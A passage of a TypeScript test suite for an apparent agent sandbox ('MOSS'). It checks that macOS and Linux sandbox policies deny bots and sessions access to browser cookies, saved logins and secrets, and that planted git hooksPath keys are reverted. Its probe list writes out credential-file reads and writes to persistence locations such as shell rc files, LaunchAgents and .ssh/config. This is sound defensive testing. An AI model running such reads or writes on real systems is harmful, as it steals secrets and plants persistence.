        // What escalates (#355's review): a browser's cookies and saved logins, the secrets by name (macOS keeps them in
        // the Keychain, the names are denied all the same), the SDK's settings, a runtime's provider state.
        const escalations = [join(moss, "browser", "profiles", "p1", "Default", "Cookies"), join(moss, "browser", "profiles", "p1", "Default", "Login Data"),
          join(moss, "secrets.enc"), join(moss, "secrets.key"), join(moss, "sdk", "settings.json"),
          join(moss, "projects", "k", "s.provider-state.jsonl"), join(moss, "sdk", "projects", "k", "s.provider-state.jsonl")];
        const fence = new MossFence({ os: "macos", home, mossHome: moss, temp: join(root, "tmp") });
        const ctx = fenceContextFor(caller);
        const policy = fence.policy(ctx);
        const profile = macFenceProfile({ policy, mossHome: moss, home, perUserTemp: null, caller: callerPlaces(moss, "macos", ctx) });
        type Probe = { shell: string; op: "read" | "write" | "unlink"; path: string };
        const P: Probe[] = [
          { shell: `cat '${join(moss, "settings.json")}'`, op: "read", path: join(moss, "settings.json") },
          { shell: `echo x >> '${join(moss, "settings.json")}'`, op: "write", path: join(moss, "settings.json") },
          { shell: `cat '${join(moss, "run", "tok")}'`, op: "read", path: join(moss, "run", "tok") },
          { shell: `cat '${join(moss, "bots", "luna", "agents", "t.json")}'`, op: "read", path: join(moss, "bots", "luna", "agents", "t.json") },
          { shell: `echo x >> '${join(moss, "bots", "luna", "agents", "t.json")}'`, op: "write", path: join(moss, "bots", "luna", "agents", "t.json") },
          { shell: `echo x > '${join(moss, "bots", "luna", "agents", "new.json")}'`, op: "write", path: join(moss, "bots", "luna", "agents", "new.json") },
          { shell: `cat '${join(moss, "bots", "luna", "memory", "MEMORY.md")}'`, op: "read", path: join(moss, "bots", "luna", "memory", "MEMORY.md") },
          { shell: `echo x >> '${join(moss, "bots", "luna", "memory", "MEMORY.md")}'`, op: "write", path: join(moss, "bots", "luna", "memory", "MEMORY.md") },
          { shell: `echo x > '${join(moss, "bots", "luna", "memory", "new.md")}'`, op: "write", path: join(moss, "bots", "luna", "memory", "new.md") },
          { shell: `rm '${join(moss, "bots", "luna", "memory", "MEMORY.md")}'`, op: "unlink", path: join(moss, "bots", "luna", "memory", "MEMORY.md") },
          { shell: `cat '${join(moss, "bots", "sol", "memory", "MEMORY.md")}'`, op: "read", path: join(moss, "bots", "sol", "memory", "MEMORY.md") },
          { shell: `ls '${join(moss, "bots")}'`, op: "read", path: join(moss, "bots") },
          { shell: `cat '${join(moss, "projects", "k", "s.jsonl")}'`, op: "read", path: join(moss, "projects", "k", "s.jsonl") },
          { shell: `cat '${join(moss, "sessions-runtime", "rt.json")}'`, op: "read", path: join(moss, "sessions-runtime", "rt.json") },
          ...escalations.map((path) => ({ shell: `cat '${path}'`, op: "read" as const, path })),
          { shell: `cat '${join(moss, "sdk", "projects", "k", "s.jsonl")}'`, op: "read", path: join(moss, "sdk", "projects", "k", "s.jsonl") },
          { shell: `ls '${join(moss, "browser")}'`, op: "read", path: join(moss, "browser") },
          { shell: `echo x > '${join(moss, "plugins-state", "evil")}'`, op: "write", path: join(moss, "plugins-state", "evil") },
          { shell: `echo x > '${join(moss, "sdk", "evil")}'`, op: "write", path: join(moss, "sdk", "evil") },
          { shell: `cat '${join(home, "project", "a.txt")}'`, op: "read", path: join(home, "project", "a.txt") },
          { shell: `echo x >> '${join(home, "project", "a.txt")}'`, op: "write", path: join(home, "project", "a.txt") },
          { shell: `echo x > '${join(home, "project", "new.txt")}'`, op: "write", path: join(home, "project", "new.txt") },
          { shell: `rm '${join(home, "project", "del.txt")}'`, op: "unlink", path: join(home, "project", "del.txt") },
          { shell: `cat '${join(ownOutputs, "r.md")}'`, op: "read", path: join(ownOutputs, "r.md") },
          { shell: `echo x >> '${join(ownOutputs, "r.md")}'`, op: "write", path: join(ownOutputs, "r.md") },
          { shell: `echo x > '${join(ownOutputs, "new.md")}'`, op: "write", path: join(ownOutputs, "new.md") },
          { shell: `rm '${join(ownOutputs, "del.md")}'`, op: "unlink", path: join(ownOutputs, "del.md") },
          { shell: `rmdir '${ownOutputs}'`, op: "unlink", path: ownOutputs },
          { shell: `ls '${ownOutputs}'`, op: "read", path: ownOutputs },
          { shell: `echo x > '${join(ownScratch, "new.md")}'`, op: "write", path: join(ownScratch, "new.md") },
          { shell: `echo x > '${join(ownRoutines, "new.md")}'`, op: "write", path: join(ownRoutines, "new.md") },
          { shell: `echo x > '${join(ownPluginData, "new.json")}'`, op: "write", path: join(ownPluginData, "new.json") },
          { shell: `echo x > '${join(moss, "plugin-data", "luna", "new.json")}'`, op: "write", path: join(moss, "plugin-data", "luna", "new.json") },
          { shell: `echo x > '${join(home, ".zshrc")}'`, op: "write", path: join(home, ".zshrc") },
          { shell: `echo x > '${join(home, ".bash_logout")}'`, op: "write", path: join(home, ".bash_logout") },
          { shell: `echo x > '${join(home, ".zlogout")}'`, op: "write", path: join(home, ".zlogout") },
          { shell: `echo x > '${join(home, ".gitconfig")}'`, op: "write", path: join(home, ".gitconfig") },
          { shell: `echo x > '${join(home, ".config", "git", "config")}'`, op: "write", path: join(home, ".config", "git", "config") },
          { shell: `echo x > '${join(home, ".ssh", "config")}'`, op: "write", path: join(home, ".ssh", "config") },
          { shell: `echo x > '${join(home, "bin", "evil")}'`, op: "write", path: join(home, "bin", "evil") },
          { shell: `echo x > '${join(home, ".local", "bin", "evil")}'`, op: "write", path: join(home, ".local", "bin", "evil") },
          { shell: `echo x > '${join(home, ".config", "fish", "conf.d", "evil.fish")}'`, op: "write", path: join(home, ".config", "fish", "conf.d", "evil.fish") },
          { shell: `echo x > '${join(home, ".config", "environment.d", "evil.conf")}'`, op: "write", path: join(home, ".config", "environment.d", "evil.conf") },
          { shell: `echo x > '${join(home, ".config", "plasma-workspace", "env", "evil.sh")}'`, op: "write", path: join(home, ".config", "plasma-workspace", "env", "evil.sh") },
          { shell: `echo x > '${join(home, "Library", "LaunchAgents", "evil.plist")}'`, op: "write", path: join(home, "Library", "LaunchAgents", "evil.plist") },
          { shell: `echo x > '${join(home, ".vimrc")}'`, op: "write", path: join(home, ".vimrc") },
          { shell: `echo x > '${join(home, ".vim", "evil.vim")}'`, op: "write", path: join(home, ".vim", "evil.vim") },
          { shell: `echo x > '${join(home, ".config", "nvim", "evil.lua")}'`, op: "write", path: join(home, ".config", "nvim", "evil.lua") },
          { shell: `echo x > '${join(home, ".emacs")}'`, op: "write", path: join(home, ".emacs") },
          { shell: `echo x > '${join(home, ".gnupg", "gpg.conf")}'`, op: "write", path: join(home, ".gnupg", "gpg.conf") },
          { shell: `echo x > '${join(home, ".config", "pip", "evil.conf")}'`, op: "write", path: join(home, ".config", "pip", "evil.conf") },
          { shell: `echo x > '${join(home, ".bunfig.toml")}'`, op: "write", path: join(home, ".bunfig.toml") },
          { shell: `echo x > '${join(home, ".bun", "bin", "evil")}'`, op: "write", path: join(home, ".bun", "bin", "evil") },
          { shell: `echo x > '${join(home, ".npmrc")}'`, op: "write", path: join(home, ".npmrc") },
          { shell: `echo x > '${join(home, ".cargo", "bin", "evil")}'`, op: "write", path: join(home, ".cargo", "bin", "evil") },
          { shell: `echo x > '${join(home, ".cargo", "config.toml")}'`, op: "write", path: join(home, ".cargo", "config.toml") },
          { shell: `echo x > '${join(home, ".bash_aliases")}'`, op: "write", path: join(home, ".bash_aliases") },
          { shell: `echo x > '${join(home, ".oh-my-zsh", "custom", "evil.zsh")}'`, op: "write", path: join(home, ".oh-my-zsh", "custom", "evil.zsh") },
          { shell: `echo x > '${join(home, "Library", "Preferences", "com.apple.loginwindow.plist")}'`, op: "write", path: join(home, "Library", "Preferences", "com.apple.loginwindow.plist") },
          { shell: `echo x > '${join(home, "Library", "Scripts", "evil.sh")}'`, op: "write", path: join(home, "Library", "Scripts", "evil.sh") },
          { shell: `echo x > '${join(home, "project", ".git", "config")}'`, op: "write", path: join(home, "project", ".git", "config") },
        ];
        const script = P.map((pr, i) => `{ ${pr.shell}; } >/dev/null 2>&1; echo "${i}:$?";`).join("\n");
        const proc = Bun.spawn(["/usr/bin/sandbox-exec", "-p", profile, "/bin/sh", "-c", script], { stdout: "pipe", stderr: "pipe" });
        const out = await new Response(proc.stdout).text();
        await proc.exited;
        const codes = new Map(out.trim().split("\n").map((l) => l.split(":") as [string, string]).map(([i, c]) => [Number(i), c === "0"]));
        expect(codes.size).toBe(P.length);
        for (const [i, pr] of P.entries()) {
          const expected = policyAllows(policy, pr.op, pr.path, "macos");
          expect([caller, pr.op, pr.path, codes.get(i)]).toEqual([caller, pr.op, pr.path, expected]);
          if (escalations.includes(pr.path)) expect([caller, pr.path, codes.get(i)]).toEqual([caller, pr.path, false]);
        }
      } finally { rmSync(root, { recursive: true, force: true }); }
    }
  }, 120_000);
});

describe("the Linux sandbox's mounts, as arguments", () => {
  test("a link on the way to a fenced item is held: its folder read-only, its other entries bound back, the link not (#392's review)", () => {
    const dirs = new Set(["/h", "/h/dotfiles", "/h/dotfiles/sub", "/h/p", "/h/.moss", "/t"]);
    const files = new Set(["/h/dotfiles/notes.md"]);
    const links = new Set(["/h/dotfiles/gitconfig"]);
    const fs = {
      kind: (p: string) => (dirs.has(p) ? "dir" as const : files.has(p) ? "file" as const : links.has(p) ? "other" as const : null),
      list: (d: string) => [...dirs, ...files, ...links].filter((p) => p !== d && p.startsWith(`${d}/`) && !p.slice(d.length + 1).includes("/")).map((p) => p.slice(d.length + 1)),
    };
    const policy = { allowWrite: ["/h", "/t"], denyWrite: ["/h/dotfiles2/real", "/h/.moss"], denyRead: ["/h/.moss"], holdLinks: ["/h/dotfiles/gitconfig"],
      closedDoors: [], blockedAddresses: [], network: "none" as const };
    const plan = bwrapPlan({ mossHome: "/h/.moss", cwd: "/h/p", uid: 1000, fs, policy });
    const s = plan.args.join(" ");
    expect(s).toContain("--ro-bind /h/dotfiles /h/dotfiles");
    expect(s).toContain("--bind /h/dotfiles/notes.md /h/dotfiles/notes.md");
    expect(s).toContain("--bind /h/dotfiles/sub /h/dotfiles/sub");
    expect(s).not.toContain("--bind /h/dotfiles/gitconfig");
    expect(plan.held).toContainEqual({ folder: "/h/dotfiles", because: "/h/dotfiles/gitconfig", link: true });
  });

  test("the folders above a held link are mount points: a deep ~/a/b/c/gitconfig can't have ~/a/b renamed (#392's review)", () => {
    const dirs = new Set(["/h", "/h/a", "/h/a/b", "/h/a/b/c", "/h/a/x", "/h/p", "/h/.moss", "/t"]);
    const links = new Set(["/h/a/b/c/gitconfig"]);
    const fs = {
      kind: (p: string) => (dirs.has(p) ? "dir" as const : links.has(p) ? "other" as const : null),
      list: (d: string) => [...dirs, ...links].filter((p) => p !== d && p.startsWith(`${d}/`) && !p.slice(d.length + 1).includes("/")).map((p) => p.slice(d.length + 1)),
    };
    const policy = { allowWrite: ["/h", "/t"], denyWrite: ["/h/real/deep", "/h/.moss"], denyRead: ["/h/.moss"], holdLinks: ["/h/a/b/c/gitconfig"],
      closedDoors: [], blockedAddresses: [], network: "none" as const };
    const s = bwrapPlan({ mossHome: "/h/.moss", cwd: "/h/p", uid: 1000, fs, policy }).args.join(" ");
    expect(s).toContain("--bind /h/a/b /h/a/b");
    expect(s).toContain("--bind /h/a /h/a");
    expect(s).toContain("--ro-bind /h/a/b/c /h/a/b/c");
    // Shallowest first (the review's live run): `~` read-only and `~/a` bound back, then the `~/a/b` holder, then the
    // link's own folder read-only last. A later mount covers what an earlier one put below it.
    const order = ["--ro-bind /h /h ", "--bind /h/a /h/a ", "--bind /h/a/b /h/a/b ", "--ro-bind /h/a/b/c /h/a/b/c "].map((x) => `${s} `.indexOf(x));
    expect(order.every((i) => i >= 0)).toBe(true);
    expect([...order].sort((x, y) => x - y)).toEqual(order);
  });

  test("the MOSS home is a tmpfs view holding nothing without a caller; outside items read-only", () => {
    const dirs = new Set(["/h", "/h/.moss", "/h/.moss/settings", "/h/.moss/run", "/h/dev", "/h/dev/luna", "/t", "/run/user/1000"]);
    const files = new Set(["/h/.moss/settings.json", "/h/.moss/notes.txt"]);
    const fs = {
      kind: (p: string) => (dirs.has(p) ? "dir" as const : files.has(p) ? "file" as const : null),
      list: (d: string) => [...dirs, ...files].filter((p) => p !== d && p.startsWith(`${d}/`) && !p.slice(d.length + 1).includes("/")).map((p) => p.slice(d.length + 1)),
    };
    const a = bwrapArgs({ mossHome: "/h/.moss", cwd: "/h/p", uid: 1000, fs, policy: {
      allowWrite: ["/h", "/t"], denyWrite: ["/h/.moss", "/h/.moss/settings.json", "/h/.moss/settings", "/h/dev/luna"],
      denyRead: ["/h/.moss", "/h/.moss/run"], closedDoors: ["systemd-run"], blockedAddresses: [], network: "none" } });
    const s = a.join(" ");
    expect(s.startsWith("--die-with-parent --new-session --unshare-net --unshare-pid")).toBe(true);
    expect(s).toContain("--ro-bind / / --dev /dev --proc /proc --bind /h /h --bind /t /t");
    // The home is a tmpfs view: nothing of it is bound back without a caller.
    expect(s).toContain("--tmpfs /h/.moss");
    expect(s).toContain("--remount-ro /h/.moss");
    expect(s).not.toContain("--ro-bind /h/.moss ");
    expect(s).not.toContain("--bind /h/.moss/settings ");
    expect(s).not.toContain("--bind /h/.moss/notes.txt ");
    // The top folders exist so a runner can list its own (empty) view.
    for (const t of ["bots", "outputs", "scratch", "routines", "plugin-data"]) expect(s).toContain(`--dir /h/.moss/${t}`);
    // Outside the home: the development folder read-only where it is, its holder a mount point.
    expect(s).toContain("--bind /h/dev /h/dev"); // holds a development folder: a mount point, so it can't be renamed
    expect(s).toContain("--ro-bind /h/dev/luna /h/dev/luna");
    expect(s).toContain("--tmpfs /run/user/1000");
    expect(s.endsWith("--chdir /h/p")).toBe(true);
  });

  test("the caller's view: a bot's open access over the home's entries read-only; anyone else's own folders alone in a tmpfs view", () => {
    const dirs = new Set(["/h", "/h/.moss", "/h/.moss/bots", "/h/.moss/bots/luna", "/h/.moss/bots/luna/memory",
      "/h/.moss/bots/luna/agents", "/h/.moss/bots/sol", "/h/.moss/bots/sol/memory",
      "/h/.moss/outputs", "/h/.moss/outputs/s1", "/h/.moss/outputs/c1", "/h/.moss/outputs/a1",
      "/h/.moss/scratch", "/h/.moss/scratch/luna",
      "/h/.moss/routines", "/h/.moss/routines/luna", "/h/.moss/sdk", "/h/.moss/sdk/projects",
      "/h/.moss/sdk/projects/key", "/h/p"]);
    const files = new Set(["/h/.moss/sdk/projects/key/s.jsonl", "/h/.moss/bots/luna/memory/MEMORY.md"]);
    const fs = {
      kind: (p: string) => (p === "/h/.moss/projects" ? "other" as const : dirs.has(p) ? "dir" as const : files.has(p) ? "file" as const : null),
      list: (d: string) => [...dirs, ...files].filter((p) => p !== d && p.startsWith(`${d}/`) && !p.slice(d.length + 1).includes("/")).map((p) => p.slice(d.length + 1)),
    };
    const policy = { allowWrite: ["/h"], denyWrite: ["/h/.moss", "/h/.moss/sdk/projects", "/h/.moss/projects"],
      denyRead: ["/h/.moss", "/h/.moss/sdk/projects", "/h/.moss/projects"], closedDoors: [], blockedAddresses: [], network: "none" as const };
    const owner = callerPlaces("/h/.moss", "linux", { sessionId: "s1", memoryOf: "luna" });
    const s = bwrapArgs({ mossHome: "/h/.moss", cwd: "/h/p", uid: 1000, fs, caller: owner, policy }).join(" ");
    // A bot's own conversation (the owner's ruling of November 9 and its amendment): the home's entries read-only in a
    // tmpfs view, every bot's memory and scratch and its own outputs and routines read-write over it.
    expect(s).toContain("--tmpfs /h/.moss ");
    expect(s).not.toContain("--ro-bind /h/.moss /h/.moss ");
    expect(s).toContain("--ro-bind /h/.moss/bots /h/.moss/bots");
    expect(s).toContain("--bind /h/.moss/bots/luna/memory /h/.moss/bots/luna/memory");
    expect(s).toContain("--bind /h/.moss/bots/sol/memory /h/.moss/bots/sol/memory");
    expect(s).toContain("--bind /h/.moss/outputs/s1 /h/.moss/outputs/s1");
    expect(s).not.toContain("--bind /h/.moss/outputs/c1");
    expect(s).toContain("--bind /h/.moss/scratch/luna /h/.moss/scratch/luna");
    expect(s).toContain("--bind /h/.moss/routines/luna /h/.moss/routines/luna");
    // What the policy read-denies by name never enters the view: a folder that holds one is a bare directory with its
    // other entries bound one by one.
    expect(s).toContain("--dir /h/.moss/sdk ");
    expect(s).not.toContain("/h/.moss/sdk/projects");
    expect(s).not.toContain("/h/.moss/projects");
    expect(s).toContain("--remount-ro /h/.moss ");
    // A coding session or an agent: only its own outputs, no bot folder at all.
    for (const ctx of [{ sessionId: "c1" }, { sessionId: "a1" }]) {
      const other = bwrapArgs({ mossHome: "/h/.moss", cwd: "/h/p", uid: 1000, fs, caller: callerPlaces("/h/.moss", "linux", ctx), policy }).join(" ");
      expect(other).toContain("--tmpfs /h/.moss");
      expect(other).toContain(`--bind /h/.moss/outputs/${ctx.sessionId} /h/.moss/outputs/${ctx.sessionId}`);
      expect(other).not.toContain("bots/luna");
      expect(other).not.toContain("bots/sol");
    }
  });
});

describe("a bot's Linux view of the home (#355)", () => {
  const H = "/h/.moss";
  const dirs = new Set(["/h", H, `${H}/bots`, `${H}/bots/luna`, `${H}/bots/luna/memory`, `${H}/scratch`, `${H}/scratch/luna`,
    `${H}/browser`, `${H}/browser/profiles`, `${H}/browser/profiles/p1`, `${H}/browser/profiles/p1/Default`, `${H}/sdk`,
    `${H}/sdk/projects`, `${H}/sdk/projects/k`, `${H}/projects`, `${H}/projects/k`, `${H}/credentials`, `${H}/outputs`,
    `${H}/outputs/s1`, "/h/p"]);
  const files = new Set([`${H}/browser/profiles/p1/Default/Cookies`, `${H}/browser/profiles/p1/Default/Login Data`,
    `${H}/sdk/settings.json`, `${H}/sdk/.moss.json`, `${H}/sdk/projects/k/s1.jsonl`, `${H}/sdk/projects/k/s1.provider-state.jsonl`,
    `${H}/projects/k/s1.jsonl`, `${H}/projects/k/s1.provider-state.jsonl`, `${H}/secrets.key`, `${H}/settings.json`]);
  const fs = {
    kind: (p: string) => (dirs.has(p) ? "dir" as const : files.has(p) ? "file" as const : null),
    list: (d: string) => [...dirs, ...files].filter((p) => p !== d && p.startsWith(`${d}/`) && !p.slice(d.length + 1).includes("/")).map((p) => p.slice(d.length + 1)),
  };
  const args = () => {
    const fence = new MossFence({ os: "linux", home: "/h", mossHome: H, temp: "/tmp/t" });
    const caller: Caller = { kind: "session", sessionId: "s1", sessionKind: "bot", bot: "luna" };
    const ctx = fenceContextFor(caller);
    const policy = fence.policy(ctx);
    return bwrapArgs({ mossHome: H, cwd: "/h/p", uid: 1000, fs, caller: callerPlaces(H, "linux", ctx), policy }).join(" ");
  };

  test("the browser profiles, the secrets, the SDK's settings and copies never enter it, there or not at the start", () => {
    const s = args();
    expect(s).toContain(`--tmpfs ${H} `);
    for (const gone of ["browser", "credentials", "sdk/settings.json", "sdk/.moss.json", "secrets.key", "secrets.enc", "secrets.key.cred"])
      expect(s).not.toContain(`${H}/${gone}`);
    // The secrets files are not on disk yet: the view is a tmpfs, so one made mid-run never appears in it.
    expect(s).not.toContain("secrets.enc");
    expect(s).toContain(`--ro-bind ${H}/settings.json ${H}/settings.json`);
    expect(s).toContain(`--dir ${H}/sdk `);
    expect(s).toContain(`--bind ${H}/scratch/luna ${H}/scratch/luna`);
    expect(s).toContain(`--bind ${H}/bots/luna/memory ${H}/bots/luna/memory`);
  });

  test("a runtime's provider-state sidecar is masked; the transcript beside it stays readable", () => {
    const s = args();
    expect(s).toContain(`--ro-bind /dev/null ${H}/projects/k/s1.provider-state.jsonl`);
    expect(s).toContain(`--ro-bind /dev/null ${H}/sdk/projects/k/s1.provider-state.jsonl`);
    expect(s).not.toContain(`/dev/null ${H}/projects/k/s1.jsonl`);
    expect(s).not.toContain(`/dev/null ${H}/sdk/projects/k/s1.jsonl`);
    expect(s.indexOf(`/dev/null ${H}/projects/k/s1.provider-state.jsonl`)).toBeGreaterThan(s.indexOf(`--ro-bind ${H}/projects ${H}/projects`));
  });

  test("past the cap, the folders holding the sidecars are hidden whole: the arguments stay bounded at 10k sessions", () => {
    const many = new Set(files);
    for (let i = 0; i < 10_000; i++) many.add(`${H}/projects/k/m${i}.provider-state.jsonl`);
    const big = { kind: (p: string) => (dirs.has(p) ? "dir" as const : many.has(p) ? "file" as const : null),
      list: (d: string) => [...dirs, ...many].filter((p) => p !== d && p.startsWith(`${d}/`) && !p.slice(d.length + 1).includes("/")).map((p) => p.slice(d.length + 1)) };
    const fence = new MossFence({ os: "linux", home: "/h", mossHome: H, temp: "/tmp/t" });
    const caller: Caller = { kind: "session", sessionId: "s1", sessionKind: "bot", bot: "luna" };
    const ctx = fenceContextFor(caller);
    const args = bwrapArgs({ mossHome: H, cwd: "/h/p", uid: 1000, fs: big, caller: callerPlaces(H, "linux", ctx), policy: fence.policy(ctx) });
    const s = args.join(" ");
    expect(s).toContain(`--tmpfs ${H}/projects/k --remount-ro ${H}/projects/k`);
    expect(s).toContain(`--tmpfs ${H}/sdk/projects/k --remount-ro ${H}/sdk/projects/k`);
    expect(s).not.toContain("/dev/null /h/.moss/projects/k/m1.");
    expect(args.length).toBeLessThan(200);
  });
});

describe("the session's own repo", () => {
  test("ownRepoHooks finds the repo holding the cwd, without following links; elsewhere null", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-repo-")));
    const home = join(root, "home");
    mkdirSync(join(home, "project", "sub"), { recursive: true });
    mkdirSync(join(home, "project", ".git", "hooks"), { recursive: true });
    try {
      expect(ownRepoHooks(join(home, "project", "sub"), home)).toBe(join(home, "project", ".git", "hooks"));
      expect(ownRepoHooks(join(home, "project"), home)).toBe(join(home, "project", ".git", "hooks"));
      expect(ownRepoHooks(join(home, "elsewhere"), home)).toBeNull();
      expect(ownRepoHooks(join(root, "outside"), home)).toBeNull();
      symlinkSync(join(home, "project"), join(home, "linked"));
      expect(ownRepoHooks(join(home, "linked", "sub"), home)).toBeNull(); // the link itself isn't climbed through
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("mkdirNoLinks makes plain folders and refuses links", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-mkdir-")));
    try {
      const fresh = join(root, "a", "b");
      mkdirNoLinks(fresh);
      expect(existsSync(fresh)).toBe(true);
      expect((statSync(fresh).mode & 0o777)).toBe(0o700);
      const linked = join(root, "l");
      symlinkSync(join(root, "a"), linked);
      expect(() => mkdirNoLinks(join(linked, "c"))).toThrow(/link/);
      expect(existsSync(join(linked, "c"))).toBe(false);
      writeFileSync(join(root, "f"), "x");
      mkdirNoLinks(join(root, "f", "c")); // a file where folders go: left alone, the read-only bind still covers it
      expect(existsSync(join(root, "f", "c"))).toBe(false);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("repoConfigFiles watches the repo config, its worktree config, submodule configs, and a worktree's shared config", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-repocfg-")));
    try {
      const repo = join(root, "repo");
      mkdirSync(join(repo, ".git", "modules", "sub"), { recursive: true });
      writeFileSync(join(repo, ".git", "config"), "[core]\n\trepositoryformatversion = 0\n");
      const files = repoConfigFiles(repo);
      expect(files).toContain(join(repo, ".git", "config"));
      expect(files).toContain(join(repo, ".git", "config.worktree"));
      expect(files).toContain(join(repo, ".git", "modules", "sub", "config"));
      // A linked worktree: its own config plus the shared one.
      const wt = join(root, "wt");
      mkdirSync(wt, { recursive: true });
      writeFileSync(join(wt, ".git"), "gitdir: /common/.git/worktrees/wt\n");
      const wfiles = repoConfigFiles(wt);
      expect(wfiles).toContain(join("/common/.git/worktrees/wt", "config"));
      expect(wfiles).toContain(join("/common/.git", "config"));
      // A planted link resolves nothing.
      const linked = join(root, "linked");
      mkdirSync(linked, { recursive: true });
      symlinkSync(join(repo, ".git"), join(linked, ".git"));
      expect(repoConfigFiles(linked)).toEqual([]);
      expect(repoConfigFiles(join(root, "missing"))).toEqual([]);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("revertPlantedGitKeys renames a temp file over and leaves no strays", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-revert-")));
    try {
      const cfg = join(root, "config");
      writeFileSync(cfg, "[user]\n\tname = Luna\n");
      const before = new Map([[cfg, readFileSync(cfg, "utf8")]]);
      writeFileSync(cfg, "[user]\n\tname = Luna\n[core]\n\thooksPath = /tmp/evil\n");
      const note = revertPlantedGitKeys(before);
      expect(note).toMatch(/core\.hookspath/);
      expect(readFileSync(cfg, "utf8")).toBe("[user]\n\tname = Luna\n"); // the emptied [core] goes too (#321's review)
      // No temp strays in the folder: git's lockfile is renamed over, never left behind.
      expect(readdirSync(root)).toEqual(["config"]);
      // An unchanged file is left alone (null note).
      expect(revertPlantedGitKeys(new Map([[cfg, readFileSync(cfg, "utf8")]]))).toBeNull();
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("revertPlantedGitKeys falls back to the pre-run bytes when git still sees the key (not reverted)", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-revert-")));
    try {
      const cfg = join(root, "config");
      const prev = "[user]\n\tname = Luna\n[core]\n\teditor = vim\n";
      writeFileSync(cfg, prev);
      const before = new Map([[cfg, prev]]);
      // A valueless hooksPath: git reads boolean true, the line revert cannot drop it.
      writeFileSync(cfg, `${prev}\thooksPath\n`);
      const note = revertPlantedGitKeys(before);
      expect(note).toMatch(/not reverted/);
      expect(note).toMatch(/core\.hookspath/);
      // The pre-run bytes are back, byte for byte.
      expect(readFileSync(cfg, "utf8")).toBe(prev);
      expect(readdirSync(root)).toEqual(["config"]); // no lockfile stray
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("revertPlantedGitKeys removes an appeared file it cannot cleanly revert", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-revert-")));
    try {
      const cfg = join(root, "config");
      const before = new Map([[cfg, null]]);
      writeFileSync(cfg, "[core]\n\thooksPath\n");
      const note = revertPlantedGitKeys(before);
      expect(note).toMatch(/not reverted/);
      expect(existsSync(cfg)).toBe(false);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("a run's end does the same with git's reading made ahead: the key reverted, the earlier bytes back, an appeared file removed", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-revert-")));
    try {
      const [plain, odd, appeared, same] = ["plain", "odd", "appeared", "same"].map((n) => join(root, n)) as [string, string, string, string];
      const luna = "[user]\n\tname = Luna\n", vim = `${luna}[core]\n\teditor = vim\n`;
      writeFileSync(plain, `${luna}[core]\n\thooksPath = /tmp/evil\n`);
      writeFileSync(odd, `${vim}\thooksPath\n`);
      writeFileSync(appeared, "[core]\n\thooksPath\n");
      writeFileSync(same, luna);
      const note = await revertPlantedGitKeysLater(new Map([[plain, luna], [odd, vim], [appeared, null], [same, luna]]));
      expect(note).toContain(`${plain}: reverted risky git keys (core.hookspath)`);
      expect(note).toContain(`${odd}: could not revert`);
      expect([readFileSync(plain, "utf8"), readFileSync(odd, "utf8"), existsSync(appeared), readFileSync(same, "utf8")]).toEqual([luna, vim, false, luna]);
      expect(await revertPlantedGitKeysLater(new Map([[same, luna]]))).toBeNull();
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("git is asked once about each text a check compares and about what it would write; the check itself asks nothing", async () => {
    const before = "[user]\n\tname = Luna\n", after = `${before}[core]\n\thooksPath = /tmp/evil\n`;
    const read = await readAheadWithGit([[before, after]]);
    const fixed = revertWatchedGitChanges(after, watchedGitChanges(before, after, read));
    expect(read(after)?.get("core.hookspath")).toEqual(["/tmp/evil"]);
    // Kept answers: the very same reading each time.
    for (const text of [before, after, fixed]) { expect(read(text)).not.toBeNull(); expect(read(text)).toBe(read(text)); }
  });

  test("writeLocked never leaves a config.lock behind, and keeps the user's mode", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-lock-")));
    try {
      const cfg = join(root, "config");
      writeFileSync(cfg, "[user]\n\tname = Luna\n");
      chmodSync(cfg, 0o644);
      // The landed write keeps the 0644 mode (not the 0600 lock mode), and the user's git reads it.
      expect(writeLocked(cfg, "[user]\n\tname = Sol\n", "[user]\n\tname = Luna\n")).toBe("ok");
      expect(readFileSync(cfg, "utf8")).toBe("[user]\n\tname = Sol\n");
      expect(statSync(cfg).mode & 0o777).toBe(0o644);
      expect(Bun.spawnSync(["git", "config", "--file", cfg, "--list"]).exitCode).toBe(0);
      // A changed re-read refuses without clobbering — and without a lock stray.
      writeFileSync(cfg, "[user]\n\tname = Luna\n");
      expect(writeLocked(cfg, "[user]\n\tname = Sol\n", "[user]\n\tname = Stale\n")).toBe("changed");
      expect(readFileSync(cfg, "utf8")).toBe("[user]\n\tname = Luna\n");
      expect(existsSync(`${cfg}.lock`)).toBe(false);
      expect(Bun.spawnSync(["git", "config", "--file", cfg, "--list"]).exitCode).toBe(0);
      // A failed write (an unwritable folder) leaves no lock either (non-root: root bypasses modes).
      const ro = join(root, "ro");
      mkdirSync(ro);
      const locked = join(ro, "config");
      writeFileSync(locked, "x");
      if (process.geteuid?.() !== 0) {
        chmodSync(ro, 0o555);
        try {
          expect(writeLocked(locked, "y", "x")).toBe("error");
          expect(existsSync(`${locked}.lock`)).toBe(false);
        } finally { chmodSync(ro, 0o755); }
      }
      expect(readdirSync(root).sort()).toEqual(["config", "ro"]);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("includeTargets resolves include.path and includeIf paths the way git reads them", () => {
    const home = join(tmpdir(), "fake-home");
    const base = join(home, ".config", "git");
    expect(includeTargets(["[include]", "\tpath = ~/extra.inc", '[includeIf "gitdir:~/work/"]', "\tpath = ./local.inc"].join("\n"), base, home))
      .toEqual([join(home, "extra.inc"), join(base, "local.inc")]);
    expect(includeTargets(["[include]", "\tpath = /abs/other.inc"].join("\n"), base, home)).toEqual(["/abs/other.inc"]);
    expect(includeTargets("[user]\n\tname = Luna\n", base, home)).toEqual([]);
    expect(includeTargets(null, base, home)).toEqual([]);
  });

